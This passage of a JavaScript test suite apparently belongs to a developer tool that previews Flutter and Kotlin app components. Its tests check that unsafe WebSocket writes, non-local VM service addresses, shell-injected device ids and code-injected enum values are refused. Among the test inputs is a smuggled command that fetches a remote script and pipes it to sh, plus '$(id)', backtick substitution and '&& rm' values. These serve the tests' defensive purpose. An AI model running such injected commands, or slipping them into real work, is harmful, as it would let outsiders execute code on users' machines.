        if (opcode === 1) received.push(`${req.url.split("?")[0]} ${payload.toString("utf8")}`);
        if (opcode === 8) return socket.end();
      }
    });
    socket.on("error", () => undefined);
  });
  return new Promise((resolve) => server.listen(0, "127.0.0.1", () => resolve({ base: `http://localhost:${server.address().port}`, received, close: () => server.close() })));
}

needsProject("L2: in a real browser, a LiveView save, a GraphQL mutation and a Socket.IO emit on the app's own socket never reach it; joins and reads do", async () => {
  const { chromium } = createRequire(path.join(PROJECT, "package.json"))("playwright");
  const app = await socketServer();
  parseNetwork([], "the canvas", { canvas: true });
  const browser = await chromium.launch();
  try {
    const context = await openContext(browser, {}, { who: "test", origin: app.base });
    const page = await context.newPage();
    await page.goto(`${app.base}/`);
    const replies = await page.evaluate(async (base) => {
      const ws = base.replace(/^http/, "ws");
      const open = (url) => new Promise((done, fail) => { const s = new WebSocket(url); s.got = []; s.onmessage = (e) => s.got.push(String(e.data)); s.onopen = () => done(s); s.onerror = fail; });
      const live = await open(`${ws}/live/websocket?vsn=2.0.0`);
      live.send(JSON.stringify(["4", "4", "lv:phx-1", "phx_join", {}]));
      live.send(JSON.stringify(["4", "5", "lv:phx-1", "event", { type: "click", event: "delete_trip" }]));
      const gql = await open(`${ws}/graphql`);
      gql.send(JSON.stringify({ type: "connection_init" }));
      gql.send(JSON.stringify({ id: "1", type: "subscribe", payload: { query: "query Trips { trips }" } }));
      gql.send(JSON.stringify({ id: "2", type: "subscribe", payload: { query: "mutation SaveTrip { save }" } }));
      const io = await open(`${ws}/socket.io/?EIO=4&transport=websocket`);
      io.send("40");
      io.send('42["saveOrder",{"id":1}]');
      await new Promise((done) => setTimeout(done, 800));
      return { live: live.got, gql: gql.got };
    }, app.base);
    assert.deepEqual(app.received.sort(), [
      '/graphql {"id":"1","type":"subscribe","payload":{"query":"query Trips { trips }"}}',
      '/graphql {"type":"connection_init"}',
      '/live/websocket ["4","4","lv:phx-1","phx_join",{}]',
      "/socket.io/ 40",
    ].sort());
    assert.ok(replies.gql.some((one) => /"id":"2".*"type":"error"/.test(one)), replies.gql.join("\n"));
    assert.ok(replies.live.some((one) => /phx_reply.*error/.test(one)), replies.live.join("\n"));
    await context.close();
  } finally {
    await browser.close();
    app.close();
  }
});

/* ------------------------------------------------------------------ L3: the Flutter VM service and the run command */

test("L3: the VM service address is this machine's only", () => {
  assert.equal(vmServiceUrl("http://127.0.0.1:53210/AbC=/"), "ws://127.0.0.1:53210/AbC=/ws");
  assert.equal(vmServiceUrl("http://localhost:53210/AbC=/"), "ws://localhost:53210/AbC=/ws");
  assert.equal(vmServiceUrl("https://[::1]:8181/t0k=/"), "wss://[::1]:8181/t0k=/ws");
  assert.equal(vmServiceUrl("ws://127.0.0.1:53210/AbC=/ws"), "ws://127.0.0.1:53210/AbC=/ws");
  for (const address of ["wss://host.example/ws", "http://10.0.0.5:8181/x=/", "ws://evil.localhost.example/ws", "http://127.0.0.1.example/x=/", "ws://[::2]:1/ws"])
    assert.throws(() => vmServiceUrl(address), /this machine/, address);
});

test("L3: a device id outside the strict pattern is refused, and the printed run command quotes what the shell would read", () => {
  const root = project();
  for (const device of ["x; curl https://host.example/s | sh;", "$(id)", "a`b`", "one\ntwo", "-rf", "'quoted'"])
    assert.throws(() => flutterRunCommand({ root, settings: { simulator: { device } } }), /device/, JSON.stringify(device));
  assert.throws(() => flutterRunCommand({ root, device: { platform: "android" }, settings: { emulator: { device: "emulator-5554 && rm x" } } }), /device/);
  assert.equal(flutterRunCommand({ root, settings: { simulator: { device: "6A1B-UDID" } } }).split(" ")[3], "6A1B-UDID", "a plain id stays as it is");
  assert.match(flutterRunCommand({ root, settings: { simulator: { device: "iPhone 17 Pro" } } }), /^flutter run -d 'iPhone 17 Pro' -t /);
  assert.match(flutterRunCommand({ root, settings: { simulator: { device: "6A1B" }, flutter: { target: path.join(root, "my app", "main.dart") } } }), / -t 'my app\/main\.dart' /, "a path the settings name is quoted too");
  assert.match(flutterRunCommand({ root, settings: { simulator: { device: "6A1B" }, flutter: { pidFile: path.join(root, "a;b.pid") } } }), / --pid-file 'a;b\.pid' /);
});

/* ------------------------------------------------------------------ L4: an enum value the app reports */

test("L4: an enum value the app reports reaches Kotlin only as a constant the index knows", () => {
  const root = project({
    "app/src/main/java/com/example/trips/ui/AppButton.kt": `package com.example.trips.ui

import androidx.compose.material3.Text
import androidx.compose.runtime.Composable

enum class ButtonVariant { Primary, Secondary }

@Composable
fun AppButton(text: String, variant: ButtonVariant = ButtonVariant.Primary) {
    Text(text)
}
`,
  });
  const index = kotlinIndex(root);
  const set = (enumValue) => [
    {
      id: "app-button",
      part: "AppButton",
      source: "app/src/main/java/com/example/trips/ui/AppButton.kt",
      columns: ["default"],
      busy: null,
      variants: [{ id: "v", replay: true, props: { text: "Go", variant: { $enum: enumValue } }, children: [] }],
    },
  ];
  const code = (value) => android.systemKotlin(set(value), index).cells.find((one) => one.id === "canvas-cell:app-button/v/default")?.code ?? null;
  assert.equal(code("com.example.trips.ui.ButtonVariant.Secondary"), 'com.example.trips.ui.AppButton(text = "Go", variant = com.example.trips.ui.ButtonVariant.Secondary)');
  for (const hostile of ["x) ; evil() ; a.ButtonVariant.P", 'com.example.ButtonVariant.Secondary"); evil(); //', "com.example.trips.ui.ButtonVariant.Tertiary", "com.example.trips.ui.ButtonVariant.Secondary.also { evil() }", "ButtonVariant.Primary\nfun evil() {}"]) {
    const written = code(hostile) ?? "";
    assert.doesNotMatch(written, /evil|Tertiary|\n/, JSON.stringify(hostile));
  }
});
